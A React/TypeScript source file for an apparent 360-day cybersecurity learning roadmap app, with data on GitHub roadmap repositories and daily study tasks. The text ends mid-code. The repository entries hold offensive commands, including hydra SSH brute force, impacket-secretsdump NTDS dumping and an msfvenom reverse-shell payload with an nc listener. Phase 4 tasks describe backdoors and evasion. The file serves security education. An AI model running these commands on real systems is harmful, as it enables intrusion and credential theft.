import { useState, useEffect } from 'react';
import { 
  Shield, 
  Award, 
  Terminal, 
  BookOpen, 
  Briefcase, 
  Download, 
  CheckCircle, 
  Clock, 
  AlertCircle, 
  Search, 
  ExternalLink,
  Copy,
  ChevronDown,
  ChevronUp,
  FileSpreadsheet,
  Github,
  Star,
  Bookmark,
  Sparkles,
  Layers,
  Heart,
  Cpu,
  Check
} from 'lucide-react';
import ExcelJS from 'exceljs';

interface DayData {
  day: number;
  week: number;
  phaseId: string;
  phaseName: string;
  domain: string;
  topic: string;
  tasks: string[];
  primaryRes: string;
  secondaryRes: string;
  hours: number;
  difficulty: "Beginner" | "Intermediate" | "Advanced";
  outcome: string;
}

interface RepoData {
  id: string;
  name: string;
  repoPath: string;
  url: string;
  focus: string;
  description: string;
  alignment: string;
  linkedPhases: string[];
  keyTopics: string[];
  commands: { cmd: string; desc: string }[];
  resources: { name: string; url: string; badge: string }[];
  creator?: string;
  creatorUrl?: string;
}

const masteryRepos: RepoData[] = [
  {
    id: "hacker-roadmap",
    name: "Hacker Roadmap",
    repoPath: "vinitkumar/hacker-roadmap",
    url: "https://github.com/vinitkumar/hacker-roadmap",
    focus: "Hands-on Offensive Pentester Methodology",
    description: "The premier handbook for practical penetration testing. This roadmap walks through active reconnaissance, scanning tactics, automated sweeps, vulnerability vetting, exploitation rules, and system penetration.",
    alignment: "Perfect for Phase 4 (Ethical Hacking & Penetration Testing, Days 121–210)",
    linkedPhases: ["Phase 4"],
    creator: "Vinit Kumar (@vinitkumar)",
    creatorUrl: "https://github.com/vinitkumar",
    keyTopics: [
      "Active Red-Teaming Methodologies & Rules of Engagement",
      "Comprehensive Host Scanning Frameworks (Nmap parameters, Port sweeps)",
      "Automated directory spidering & hidden directory enumeration",
      "Credentials brute-forcing & multi-threaded target cracking"
    ],
    commands: [
      {
        cmd: "nmap -sC -sV -A -oN target_scan.txt 10.10.10.10",
        desc: "Scan target IP for all active services, running service versions, and standard safe script audits."
      },
      {
        cmd: "gobuster dir -u http://10.10.10.10 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html",
        desc: "Automated active directory discovery searching for hidden paths, web scripts, and directories."
      },
      {
        cmd: "hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.10 -t 4",
        desc: "Execute a multi-threaded parallel brute force attempt targeting SSH services using a wordlist."
      }
    ],
    resources: [
      { name: "Official Repository", url: "https://github.com/vinitkumar/hacker-roadmap", badge: "GitHub" },
      { name: "TryHackMe Pentest Track", url: "https://tryhackme.com/path/outline/pentesting", badge: "Lab Practice" },
      { name: "Kali Security Kit Documentation", url: "https://www.kali.org/tools/", badge: "Tool Docs" }
    ]
  },
  {
    id: "Ultimate-Hacker-Roadmap",
    name: "Ultimate Hacker Roadmap",
    repoPath: "SuriyaaAM/Ultimate-Hacker-Roadmap",
    url: "https://github.com/SuriyaaAM/Ultimate-Hacker-Roadmap",
    focus: "Low-level Systems Programming & Advanced Domain Explodes",
    description: "An academic-level deep dive into lower-level operating system internals, assembly logic, advanced Active Directory post-exploitation scenarios, LSASS memory dumping, and ticket-forgery mechanics.",
    alignment: "Perfect for Phase 3 & 4 (System Security + Exploit Delivery, Days 76–210)",
    linkedPhases: ["Phase 3", "Phase 4"],
    creator: "Suriyaa Kotti (@SuriyaaAM)",
    creatorUrl: "https://github.com/SuriyaaAM",
    keyTopics: [
      "Low-level System architecture, memory registers & assembly fundamentals",
      "Active Directory Domain infrastructure (Kerberoasting, AS-REP roasting)",
      "Mimikatz password/credentials harvesting & LSA credential caching checks",
      "PowerShell post-exploitation framework automation & lateral movement"
    ],
    commands: [
      {
        cmd: "python3 GetNPUsers.py active.directory/ -no-pass -usersfile users.txt",
        desc: "Extract Kerberos pre-authentication hashes for users mapped to AS-REP Roasting checks."
      },
      {
        cmd: "impacket-secretsdump active.directory/administrator:password@10.10.10.10 -just-dc-ntds",
        desc: "Remotely communicate with active directory domain controllers to dump the entire NTDS active directory database."
      },
      {
        cmd: "bloodhound-python -u 'user' -p 'pass' -d active.directory -dc dc01.active.directory -c All",
        desc: "Gather extensive Active Directory forest topology details to ingest paths in BloodHound UI."
      }
    ],
    resources: [
      { name: "Official Repository", url: "https://github.com/SuriyaaAM/Ultimate-Hacker-Roadmap", badge: "GitHub" },
      { name: "Impacket Software Toolset", url: "https://github.com/fortra/impacket", badge: "Exploit Toolkit" },
      { name: "AD Hacking Field Manual", url: "https://wadcoms.github.io/", badge: "Cheat Sheet" }
    ]
  },
  {
    id: "Ethical-Hacking-Roadmap",
    name: "Ethical Hacking Roadmap",
    repoPath: "SuriyaaAM/Ethical-Hacking-Roadmap",
    url: "https://github.com/SuriyaaAM/Ethical-Hacking-Roadmap",
    focus: "Certified Offensive Security Path & Exam Blueprints",
    description: "A highly-structured pathway tailored specifically for certified offensive-security tracks (CSCP, eJPT, eWPT, and OSCP targets). Covers hand-assembled payloads, memory buffer overflows, and reporting frameworks.",
    alignment: "Perfect for Phase 4: Ethical Hacking & Phase 7: Career Launch (Days 121–210 & 301–360)",
    linkedPhases: ["Phase 4", "Phase 7"],
    creator: "Suriyaa Kotti (@SuriyaaAM)",
    creatorUrl: "https://github.com/SuriyaaAM",
    keyTopics: [
      "Offensive certification syllabus path maps (eJPT, OSCP, PNPT)",
      "Targeted memory buffer overflows: EIP manipulation and bad-char isolation",
      "Handwritten payload shellcodes & evasive payload deliveries",
      "Professional OSCP-grade compromise reports & technical remediation briefs"
    ],
    commands: [
      {
        cmd: "msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f exe -o payload_backup.exe",
        desc: "Compile custom standalone windows reverse executable payload targeting listener host IP."
      },
      {
        cmd: "nc -lvnp 4444",
        desc: "Launch generic recursive multi-platform incoming TCP raw listener terminal."
      },
      {
        cmd: "pattern_create.rb -l 5000",
        desc: "Create uniquely repeating cyclic text strings to help identify direct offset parameters in buffer crashes."
      }
    ],
    resources: [
      { name: "Official Repository", url: "https://github.com/SuriyaaAM/Ethical-Hacking-Roadmap", badge: "GitHub" },
      { name: "OffSec OSCP Cert Plan", url: "https://www.offsec.com/courses/pen-200/", badge: "Syllabus Guide" },
      { name: "PortSwigger Web Academy", url: "https://portswigger.net/web-security", badge: "Active Training" }
    ]
  },
  {
    id: "awesome-ethical-hacking-resources",
    name: "Awesome Ethical Hacking Resources",
    repoPath: "vimalvaddaliya/awesome-ethical-hacking-resources",
    url: "https://github.com/vimalvaddaliya/awesome-ethical-hacking-resources",
    focus: "The Ultimate Cybersecurity Content Repository Vault",
    description: "The complete, curated companion vault covering cybersecurity learning databases. Hundreds of book titles, free courses, cheat sheets, wargame platforms, capture-the-flag contests, and active blogs.",
    alignment: "Universal study companion mapping across all 360 Days",
    linkedPhases: ["Phase 1", "Phase 2", "Phase 3", "Phase 4", "Phase 5", "Phase 6", "Phase 7"],
    creator: "Vimal Vaddaliya (@vimalvaddaliya)",
    creatorUrl: "https://github.com/vimalvaddaliya",
    keyTopics: [
      "Extensive index of active training platforms (OverTheWire, VulnHub, CyberSec Labs)",
      "Curated technical reading materials (Pentesting, Reverse Engineering, Threat Intel)",
      "UNIX privilege escalation SUID GTFOBins & Windows LOLBAS templates",
      "Reverse Engineering, cryptography, radio-frequencies, and hardware safety"
    ],
    commands: [
      {
        cmd: "curl -s https://gtfobins.github.io/ | grep -i 'suid'",
        desc: "Inspect active Unix local privilege escalation helpers using overprivileged GTFOBins mappings."
      }
    ],
    resources: [
      { name: "Official Repository", url: "https://github.com/vimalvaddaliya/awesome-ethical-hacking-resources", badge: "GitHub" },
      { name: "OverTheWire Bandit Labs", url: "https://overthewire.org/wargames/bandit/", badge: "CLI Training" },
      { name: "Hack The Box Academy", url: "https://academy.hackthebox.com/", badge: "Complex Labs" },
      { name: "GTFOBins Linux Exploit Index", url: "https://gtfobins.github.io/", badge: "Bypass Vectors" }
    ]
  },
  {
    id: "Cybersecurity-Mastery-Roadmap",
    name: "Cybersecurity Mastery Roadmap",
    repoPath: "SuriyaaAM/Cybersecurity-Mastery-Roadmap",
    url: "https://github.com/SuriyaaAM/Cybersecurity-Mastery-Roadmap",
    focus: "Dual-Sided Defensive Security & Cloud Incident Response",
    description: "Balancing red-team offenses with highly detailed blue-team cyber defenses. Features memory forensics (Volatility), SIEM analysis (Splunk query syntax), firewall designs, and cloud infrastructure compliance guidelines.",
    alignment: "Perfect for Phase 2, 5 & 6 (Fundamentals + Threat Hunting + DevSecOps, Days 31–75 & 211–300)",
    linkedPhases: ["Phase 2", "Phase 5", "Phase 6"],
    creator: "Suriyaa Kotti (@SuriyaaAM)",
    creatorUrl: "https://github.com/SuriyaaAM",
    keyTopics: [
      "Incident Response & Digital Forensics (Volatility RAM analysis, activity pipelines)",
      "SIEM Event log aggregation & query logic (Splunk Search Processing Language)",
      "Docker/Kubernetes orchestration container scans & Cloud IAM security policies",
      "Network intrusion detection systems (Snort architectures, pfSense configurations)"
    ],
    commands: [
      {
        cmd: "volatility -f win_mem_image.raw --profile=Win10x64_17134 pstree",
        desc: "Perform RAM image evaluations, plotting the active running application hierarchy trees."
      },
      {
        cmd: "yara -r -w malware_detect_rules.yar /target/host/directory/",
        desc: "Initiate multi-threaded file sweeps using custom compiled YARA pattern-match signature files."
      },
      {
        cmd: "index=security EventCode=4624 | stats count by user, src_ip | sort - count",
        desc: "Analyze SIEM events to aggregate successful system authentications, highlighting suspicious IP sources."
      }
    ],
    resources: [
      { name: "Official Repository", url: "https://github.com/SuriyaaAM/Cybersecurity-Mastery-Roadmap", badge: "GitHub" },
      { name: "Volatility Core Toolkit", url: "https://github.com/volatilityfoundation/volatility", badge: "Forensics Engine" },
      { name: "Sigma Unified Rules Index", url: "https://github.com/SigmaHQ/sigma", badge: "Threat Hunting" }
    ]
  }
];

// Compact, highly optimized dynamic generator for the 360-day curriculum
const generate360Days = (): DayData[] => {
  const data: DayData[] = [];
  
  const phaseMeta = [
    { id: "Phase 1", name: "IT & Networking Foundations", pRes: "Professor Messer Network+ | https://www.professormesser.com", sRes: "OverTheWire Bandit | https://overthewire.org" },
    { id: "Phase 2", name: "Security Fundamentals", pRes: "TryHackMe SOC Level 1 | https://tryhackme.com", sRes: "Google Cyber Cert | https://www.coursera.org" },
    { id: "Phase 3", name: "Network & System Security", pRes: "TryHackMe Network Security | https://tryhackme.com", sRes: "Nessus Essentials | https://www.tenable.com" },
    { id: "Phase 4", name: "Ethical Hacking & Penetration Testing", pRes: "TryHackMe Pentesting | https://tryhackme.com", sRes: "PortSwigger Academy | https://portswigger.net" },
    { id: "Phase 5", name: "Incident Response & Threat Hunting", pRes: "TryHackMe Cyber Defense | https://tryhackme.com", sRes: "Volatility Forensics | https://volatilityfoundation.org" },
    { id: "Phase 6", name: "DevSecOps & Cloud Security", pRes: "AWS Skill Builder | https://skillbuilder.aws", sRes: "Snyk Security | https://snyk.io" },
    { id: "Phase 7", name: "Career Launch & Portfolio", pRes: "Cybersecurity Resumes | https://resumake.io", sRes: "HackerOne Bug Bounty | https://hackerone.com" }
  ];

  for (let d = 1; d <= 360; d++) {
    let pIdx = 0;
    if (d <= 30) pIdx = 0;
    else if (d <= 75) pIdx = 1;
    else if (d <= 120) pIdx = 2;
    else if (d <= 210) pIdx = 3;
    else if (d <= 255) pIdx = 4;
    else if (d <= 300) pIdx = 5;
    else pIdx = 6;

    const pm = phaseMeta[pIdx];
    let domain = "Infrastructure Security";
    let topic = "";
    let tasks: string[] = [];
    let outcome = "";
    let diff: "Beginner" | "Intermediate" | "Advanced" = "Intermediate";
    let hours = d % 3 === 0 ? 2 : (d % 2 === 0 ? 3 : 4);

    if (pIdx === 0) { // Phase 1 (Days 1–30)
      if (d <= 7) {
        domain = "OSI Model";
        diff = "Beginner";
        const layers = ["Physical", "Data Link", "Network", "Transport", "Session", "Presentation", "Application"];
        topic = `OSI Deep Dive: Layer ${d} - ${layers[d-1]} Layer Features`;
        tasks = [
          `Study Layer ${d} primary functional characteristics and standard RFC definitions.`,
          `Identify networking equipment (routers, switches, hubs, firewalls) mapped to this layer.`,
          `Analyze header fields and encapsulation envelopes specific to Layer ${d}.`,
          `Capture a sample raw packet and isolate its Layer ${d} properties in Wireshark.`,
          `Explain how this layer negotiates flow configurations with adjacent physical boundaries.`,
          `Validate your understanding by completing custom layer-boundary quizzes.`
        ];
        outcome = `Competence in mapping network traffic payloads and debugging hardware anomalies at OSI Layer ${d}.`;
      } else if (d <= 15) {
        domain = "Core Protocols";
        diff = d <= 12 ? "Beginner" : "Intermediate";
        const prots = [
          "DNS Server Architecture & Query Lifecycles",
          "DHCP Lease Handshakes (DORA process & Snooping rules)",
          "HTTP/S Transaction Models (Request headers vs TLS layers)",
          "FTP, SFTP and SSH Cry remote terminals security",
          "Enterprise Mail Records (SMTP flows, SPF, DKIM, DMARC checks)",
          "Subnetting Math: Direct Binary decimal IP conversions",
          "Variable Length Subnet Masking (VLSM) Address allotments",
          "CIDR Notations, Prefix groupings & IP Allocation maps"
        ];
        topic = prots[d - 8];
        tasks = [
          `Inspect standard host configurations using diagnostic commands (dig, nslookup, netstat).`,
          `Delineate default TCP/UDP port parameters for this specific system protocol.`,
          `Isolate typical vulnerable configurations enabling credential injection on unencrypted networks.`,
          `Draft localized rule profiles to drop unauthorized command connections on practice targets.`,
          `Identify log event markers indicating connection timeouts or security renegotiations.`,
          "Generate 5 custom configuration files highlighting network hardening constraints."
        ];
        outcome = `Detailed capability to administer, harden, and forestall communication errors in ${topic.split(' ')[0]}.`;
      } else if (d <= 23) {
        domain = "Operating Systems";
        diff = "Intermediate";
        const osT = [
          "Linux Shell CLI Navigation & Directory Trees",
          "Linux Directory security: Chmod Permissions vs SUID bits",
          "Linux Service management: Systemctl, Daemon loops & Processes",
          "Bash Script Automation: Loops, conditional checks & Cron schedules",
          "Windows OS Security baselines: Registry keys & SAM file",
          "Windows Event Logger: Filtering auditing results (Sec logs)",
          "Windows PowerShell Essentials: Pipeline integrations",
          "Hypervisors configuration: NAT, Bridged, and Host adapter bounds"
        ];
        topic = osT[d - 16];
        tasks = [
          `Run administrative console scripts executing system status checks.`,
          `Audit localized registry keys mapping security baselines on test machines.`,
          `Write structured automation instructions to scan for loose credential archives.`,
          `Configure audit logging rules to preserve persistent operational traces.`,
          `Build isolated network bridges on guest hypervisors to prevent external asset leakage.`,
          ""
        ];
        outcome = `Skill in securely configuring and auditing host operations on Windows and Linux targets.`;
      } else {
        domain = "Wireshark Labs";
        diff = "Intermediate";
        const wT = [
          "Spinning up guest Virtual Operating systems (Kali & Ubuntu)",
          "Wireshark Promiscuous Modes & Interface Packet Captures",
          "Writing precise display filters strings to exclude system noise",
          "Isolating network communications: ARP sweeps & DNS resolved traces",
          "Carving files and reconstructing plain-text TCP data transcripts",
          "Detecting volume request attacks and port sweeps in logs",
          "Phase 1 review challenge: Resolve OverTheWire Bandits levels 0-12"
        ];
        topic = wT[d - 24];
        tasks = [
          `Launch virtualization engines and configure network interface adapters safely.`,
          `Record active network packet traces under low test execution loads.`,
          `Write compound filter syntax strings (e.g. tracking specific IP and port offsets).`,
          `Reconstruct fragmented plain-text logs to locate unencrypted user keys.`,
          `Isolate rapid host sweeps by identifying volumetric scan footprints in traffic.`,
          "Compose a brief report explaining packet findings of your network audit."
        ];
        outcome = `Capacity to capture target packet traces, apply advanced filters, and forensic trace exploits.`;
      }
    } else if (pIdx === 1) { // Phase 2 (Days 31–75)
      if (d <= 35) {
        domain = "Security Controls";
        diff = "Beginner";
        const topics = [
          "CIA Security Triad & Parkerian Hexad Paradigms",
          "Threat Modeling structures (STRIDE vs DREAD standards)",
          "Quantitative Cyber Risk calculations: Asset metrics, SLE, ALE",
          "Administrative Safeguards: Security Policies, baselines & SLAs",
          "Physical Security constraints, biometric boundaries, and social vectors"
        ];
        topic = topics[d - 31];
        tasks = [
          `Map STRIDE factors against simple web application transaction lines.`,
          `Calculate expected financial losses over custom corporate asset catalogs.`,
          `Audit enterprise compliance guidelines to identify acceptable usage gaps.`,
          `Examine physical security perimeters to block tailgating vectors.`,
          `Draft a mini security awareness training deck covering social lures.`,
          ""
        ];
        outcome = `Expertise in applying administrative models and quantitative risk equations to secure businesses.`;
      } else if (d <= 45) {
        domain = "Cryptography";
        diff = "Intermediate";
        const crypto = [
          "Symmetric block ciphers: Operating modes (AES CBC vs GCM)",
          "Asymmetric encryption algorithms: RSA keys & Diffie-Hellman exchanging",
          "Secure Hashing Systems: Collision risks & HMAC verifications",
          "Public Key Infrastructure (PKI): Cert authorities & lifecycle maps",
          "SSL/TLS handshakes, cipher suite configurations & forward secrecy",
          "Hashing secure passwords: Salting, Peppering, BCrypt and Argon2",
          "Cryptographic attacks: Rainbow tables & collision forgery methods",
          "Steganography: Hiding secret outputs inside carrier files",
          "Secure messaging standards: PGP & GPG tools encryption loops",
          "Cryptographic configuration errors: Legacy protocol weaknesses"
        ];
        topic = crypto[d - 36];
        tasks = [
          `Generate local RSA SSH key pairs in local practice terminal.`,
          `Verify file checksum signatures using SHA256 utilities in Bash/PowerShell.`,
          `Run GPG script commands to encrypt/decrypt sensitive text files.`,
          `Expose metadata tags embedded within graphic files using Exiftool CLI.`,
          `Audit a target cipher suite configuration for deprecated protocols.`,
          "Explain forward secrecy mechanics and key exchange calculations to a peer."
        ];
        outcome = `Comprehensive mastery of cryptographic algorithms, PKI administration, and hash integrity checks.`;
      } else if (d <= 55) {
        domain = "Access Management";
        diff = "Intermediate";
        const iam = [
          "IAM Lifecycle Principles (Identification, authentication, accountability)",
          "Kerberos protocol detailed flows: Ticket granting tokens (TGT)",
          "Active Directory Structures: LDAP queries & secure domain schema",
          "Identity Web federation: SAML 2.0 Assertions & SSO workflows",
          "Modern authorization: OAuth 2.0 & OpenID Connect endpoints",
          "Multi-Factor Authentication (MFA): TOTP rules & Passkey standards",
          "Access models: Discretionary (DAC) vs Mandatory (MAC) restrictions",
          "Attribute control (ABAC) vs Role clearing configurations (RBAC)",
          "Enforcing least privilege restrictions & user separations workflows",
          "Centralized Identity Lifecycle management: Audits & User Deprovisioning"
        ];
        topic = iam[d - 46];
        tasks = [
          `Draw structural layout of OAuth token exchange validation loops.`,
          `Analyze Active Directory security baselines for LDAP query exposures.`,
          `Construct an RBAC matrix assigning specific role clearances to access groups.`,
          `Implement a TOTP validation key pairing loop inside a test profile.`,
          `Configure security rules enforcing strict least-privilege folder bindings.`,
          ""
        ];
        outcome = `Detailed knowledge of enterprise identity systems and user authorization boundaries.`;
      } else if (d <= 65) {
        domain = "Defensive Infra";
        diff = "Intermediate";
        const def = [
          "Firewalls rules engines: Stateful filters vs NGFW configurations",
          "Intrusion Detection (IDS/IPS): Signature sets & Anomaly baselines",
          "Proxy systems: Reverse web proxies vs Forward content filters",
          "Active deception: Deploying Canary trap tokens on guest servers",
          "SASE edge standards: SD-WAN routing and security gateways",
          "Zero Trust Architectures: Central Policy Engines & micro-segmenting",
          "Demilitarized Zone (DMZ) Layouts & subnet partitioning rules",
          "Endpoint Protection: EDR heuristic monitors vs simple antivirus",
          "SIEM Architecture layouts: Log forwarding, parsing & aggregation",
          "Data Loss Prevention (DLP): Network, Host, and Cloud limits"
        ];
        topic = def[d - 56];
        tasks = [
          `Draft a network topology incorporating DMZ and internal zones.`,
          `Write an rule definition allowing safe public access to a web server.`,
          `Identify signs of bypass attacks against defensive gateway rules.`,
          `Set up a free Canary trap token to generate mail warnings upon system access.`,
          `Review corporate logs to optimize detection rule performance.`,
          "Audit server assets to remove legacy non-firewalled access routes."
        ];
        outcome = `Competence in configuring and auditing perimeter, network, and endpoint security controls.`;
      } else {
        domain = "Malware & OWASP";
        diff = "Intermediate";
        const ow = [
          "Malware Taxonomies: Ransomware, Rootkits, Trojans & Backdoors",
          "Social engineering scams: Spear-phishing, smishing, and pretexting",
          "OWASP Top 10 web vulnerabilities framework overview",
          "OWASP Injection: Manual SQL Injection database dumps on DVWA",
          "OWASP Broken Authentication: Accessing targets without valid cookies",
          "OWASP Sensitive Data Exposure: Locating cleartext credential logs",
          "OWASP XML External Entity (XXE) Injection parsing vulnerabilities",
          "OWASP Broken Access Control: Bypassing folder path restrictions",
          "OWASP Cross-Site Scripting (XSS) Stored and Reflected payloads",
          "Phase 2 exam review: Sit mock certified in cybersecurity (CC) targets"
        ];
        topic = ow[d - 66];
        tasks = [
          `Launch DVWA in local Kali desktop server with security set to low.`,
          `Execute basic SQL injection tests to dump tables from local database.`,
          `Audit user input parameter fields for script execution vulnerabilities.`,
          `Trace cleartext session identifiers in transit using browser dev tools.`,
          `Read security advisories for historical compliance audit failures.`,
          "Solve 100 practice mock exam questions focusing on ISC2 CC certified models."
        ];
        outcome = `Capacity to analyze, exploit under lab rules, and secure OWASP web vulnerabilities.`;
      }
    } else if (pIdx === 2) { // Phase 3 (Days 76–120)
      if (d <= 85) {
        domain = "Perimeter Lab (pfSense)";
        diff = "Intermediate";
        topic = `pfSense Firewall config: Day ${d - 75}/10 - Gateway operations`;
        tasks = [
          "Deploy pfSense virtual machine operating inside isolated virtualization environments.",
          "Partition virtual hypervisor networking adapters into WAN, LAN, and DMZ interfaces.",
          "Write stateful firewall rule parameters blocking rogue inter-LAN transit traffic.",
          "Configure pfBlockerNG packages inside pfSense to aggregate bad domain blocklists.",
          "Configure OpenVPN servers using localized trust authorities and client certificates.",
          "Monitor live interface logs to isolate rapid connection attempts on open target ports."
        ];
        outcome = `Detailed capacity to configure, segment, and secure enterprise firewall gateways using pfSense.`;
      } else if (d <= 95) {
        domain = "SIEM (Splunk Free)";
        diff = "Intermediate";
        topic = `Splunk SIEM operations: Day ${d - 85}/10 - Log aggregations & queries`;
        tasks = [
          "Establish a Splunk Free Indexing host running inside a dedicated lab Guest OS.",
          "Configure universal log forwarders on Linux virtual machines to capture auth.log records.",
          "Establish log ingestion definitions forwarding Windows system security logs to Splunk.",
          "Write Search Processing Language (SPL) queries seeking successful (4624) logon events.",
          "Structure complex SPL transaction searches detecting active password stuffing scripts.",
          "Construct a visual security dashboard panel reporting live system login metrics."
        ];
        outcome = `Competence in query structures, log correlation, and real-time dashboard authoring in Splunk SIEM.`;
      } else if (d <= 105) {
        domain = "Vulnerability Setup";
        diff = "Intermediate";
        topic = `Vulnerability Management: Day ${d - 95}/10 - Scanning & hardening`;
        tasks = [
          "Deploy Nessus Essentials or OpenVAS scanner engines within custom virtual lab loops.",
          "Perform authenticated security scanning against low-patched Linux/Windows target hosts.",
          "Translate CVSS v3 ratings into practical remediation plans, sorting out false alerts.",
          "Disable legacy communication protocols (SMBv1, SSLv3, SSH cleartext logins) on guest servers.",
          "Verify system setups against official CIS Security Benchmarks validation requirements.",
          "Scan, harden, and re-scan practice assets to verify risk level reductions mathematically."
        ];
        outcome = `Ability to organize credentialed vulnerability checks, analyze reports, and execute baselines hardening.`;
      } else {
        domain = "Active Directory & Forensic Traffic";
        diff = "Advanced";
        topic = `AD & Packet Forensics: Day ${d - 105}/15 - Enterprise security`;
        tasks = [
          "Install Windows Server evaluation images to construct a test Domain Controller.",
          "Write Active Directory Group Policy Objects (GPOs) to enforce security defaults networkwide.",
          "Query directory datasets via Bloodhound and analyze potential administrative compromise paths.",
          "Trace command and control (C2) beacon patterns inside compromised host network captures.",
          "Write customized Snort or Suricata defensive signature rules tracking automated scan tools.",
          "Configure Sysmon log captures on targets and track process creations using SwiftOnSecurity rules."
        ];
        outcome = `Acquired expert-level competency in mapping AD compromised paths, checking PCAPs, and writing snort rules.`;
      }
    } else if (pIdx === 3) { // Phase 4 (Days 121–210)
      if (d <= 140) {
        domain = "OSINT & Active Recon";
        diff = "Intermediate";
        topic = `Pentest Recon: Day ${d - 120}/20 - Target Footprinting`;
        tasks = [
          "Execute passive OSINT queries using public domain databases, DNS history logs, and WHOIS records.",
          "Locate active web subdomains using Amass, Subfinder, and certificate transparency indices.",
          "Perform service banner grabbing and web framework cataloging using wappalyzer and curl commands.",
          "Execute automated web server inspections seeking hidden directory trees using Gobuster Dir.",
          "Map public networks mapping data using Shodan CLI queries and transform structures.",
          "Execute compound port sweeps inside Nmap utilizing customizable scripting engine rules."
        ];
        outcome = `Capability to passive and actively blueprint external business footprints to expose vulnerabilities.`;
      } else if (d <= 160) {
        domain = "Scanning & Enumeration";
        diff = "Intermediate";
        topic = `Scanning Enumeration: Day ${d - 140}/20 - Service Interrogations`;
        tasks = [
          "Enumerate unhardened SMB configurations using enum4linux and smbclient connection attempts.",
          "Interrogate SNMP service communities using snmpwalk commands seeking system metadata leaks.",
          "Run interactive session interceptions inside Burp Suite Community to isolate cookie properties.",
          "Format custom brute-force parameters within Hydra targeting insecure local terminal accounts.",
          "Run dictionary password cracking tests against security hashes via Hashcat rules.",
          "Audit local system misconfigurations using LinPEAS and WinPEAS automation check scripts."
        ];
        outcome = `Mastery in executing deep protocol inspections and host configuration audits to locate attack spots.`;
      } else if (d <= 180) {
        domain = "Exploitation";
        diff = "Advanced";
        topic = `Exploit Delivery: Day ${d - 160}/20 - Vulnerability compromises`;
        tasks = [
          "Configure multi-handlers inside Metasploit to listen for reverse shell connection callbacks.",
          "Perform manual compiled C/C++ exploit delivery against legacy vulnerable staging boxes.",
          "Execute structured SQL Injection UNION queries to extract databases tables manually.",
          "Bypass folder access rules on target web servers using LFI and directory traversals.",
          "Bypass file upload restrictions to write a dynamic web shell inside target server folders.",
          "Identify and exploit a basic stack-based buffer overflow inside testing executable environments."
        ];
        outcome = `Skill in delivering manual and automated security exploits safely against web, host, and system targets.`;
      } else if (d <= 195) {
        domain = "Privilege Escalation";
        diff = "Advanced";
        topic = `Privilege Escalation: Day ${d - 180}/15 - System root compromises`;
        tasks = [
          "Isolate and exploit overprivileged user files (SUID/SGID configurations) on guest Linux terminals.",
          "Exploit misconfigured sudo access credentials using GTFOBins executable guidelines paths.",
          "Locate unquoted service paths on Windows virtual workstations to replace executable binaries.",
          "Dumping running process identities using Mimikatz tools to locate administrative tokens.",
          "Audit Active Directory configurations to exploit unsecured Kerberoasting accounts.",
          "Bypass system restrictions by installing customized MSI packages inside guest Windows environments."
        ];
        outcome = `Detailed knowledge of exploiting unhardened operating system configurations to capture administrative rights.`;
      } else {
        domain = "Post-Exploitation & Reporting";
        diff = "Advanced";
        topic = `Post-Exploit pivoting: Day ${d - 195}/15 - Lateral movement & reporting`;
        tasks = [
          "Spawning interactive and fully stable operational standard shells using python/script/socat.",
          "Establish secure network pivot routing tunnels using Chisel and Proxychains systems.",
          "Execute pass-the-hash credentials movements across host systems using crackmapexec CLI.",
          "Configure persistent system backdoors using registry keys and automated shell cron tasks.",
          "Evade basic security signatures using obfuscated script binaries compiled in Go/C.",
          "Draft highly structured OSCP-style reports outlining step-by-step compromise details and fixes."
        ];
        outcome = `Capability to manage pivot connections across complex setups, establish backdoors, and write reports.`;
      }
    } else if (pIdx === 4) { // Phase 5 (Days 211–255)
      if (d <= 225) {
        domain = "Forensics & Response";
        diff = "Intermediate";
        topic = `DFIR Operations: Day ${d - 210}/15 - Incident analyses`;
        tasks = [
          "Review incident response phases defined in NIST compliance standards guidance catalogs.",
          "Write memory acquisition scripts capturing resident system RAM metrics via specialized tools.",
          "Parse resident process tables, network sockets, and malicious drivers in Volatility memory analyzers.",
          "Compile directory and activity files timelines within Autopsy digital forensics platforms.",
          "Isolate unhardened browser database caches (Parsing SQLite databases) to track access paths.",
          "Isolate infected virtual machines using hypervisor command quarantine boundaries."
        ];
        outcome = `Skills in acquiring volatile RAM, disk forensics imaging, and tracing incident entry paths.`;
      } else if (d <= 240) {
        domain = "Threat Hunting";
        diff = "Advanced";
        topic = `Threat Hunting: Day ${d - 225}/15 - Behavioral indicators`;
        tasks = [
          "Formulate threat hunt hypotheses mapped against MITRE ATT&CK advanced threat tactics.",
          "Write customized YARA rule scripts tracking malware byte patterns inside target folders.",
          "Write compound Sigma syntax profiles query strings to identify security access irregularities.",
          "Isolate user persistence traces inside system autoruns registries and task schedules.",
          "Deconstruct email parameters (headers, MIME attachments, MX origins) identifying phishing sources.",
          "Configure Splunk alerts tracking anomalous system parent-child actions automatically."
        ];
        outcome = `Capability to write hunting blueprints, develop custom YARA signature rules, and monitor systems.`;
      } else {
        domain = "Threat Intelligence";
        diff = "Advanced";
        topic = `Threat Intelligence: Day ${d - 240}/15 - Campaign analyses`;
        tasks = [
          "Categorize threat indicators as strategic, tactical, operational, or technical assets.",
          "Map structural elements of threat actor operations using the Diamond Model frameworks.",
          "Analyze unhardened Cobalt Strike communications streams identifying specific sleep and jitter rates.",
          "Trace database actions inside AWS CloudTrail logging environments indicating resource creations.",
          "Draft direct response SLA plans and public PR statements detailing corporate breaches.",
          "Review SANS GCIH syllabus guidelines to align incident response baseline credentials."
        ];
        outcome = `Detailed capability to evaluate advanced threat grouping profiles and synthesize incident reports.`;
      }
    } else if (pIdx === 5) { // Phase 6 (Days 256–300)
      if (d <= 270) {
        domain = "Cloud Security";
        diff = "Intermediate";
        topic = `Cloud Infrastructure: Day ${d - 255}/15 - Public cloud controls`;
        tasks = [
          "Examine security boundaries of PaaS, IaaS, and SaaS public cloud models.",
          "Apply the AWS Shared Responsibility framework to map clear access constraints.",
          "Write structured JSON IAM policy blocks enforcing strict least-privilege configurations.",
          "Isolate cloud networks using custom VPC security groups and secure NACLs.",
          "Audit S3 cloud storage configurations to strictly block public read exposures globally.",
          "Scan public configurations against compliance standards using automatic CSPM tools."
        ];
        outcome = `Skills in building secure IAM profiles, segregating virtual cloud networks, and scanning buckets.`;
      } else if (d <= 285) {
        domain = "DevSecOps & Pipelines";
        diff = "Advanced";
        topic = `DevSecOps pipelines: Day ${d - 270}/15 - CI/CD securers`;
        tasks = [
          "Integrate Gitleaks commit tracking engines inside code repositories to block key leaks.",
          "Write minimized Dockerfile execution guidelines running containers under non-root profiles.",
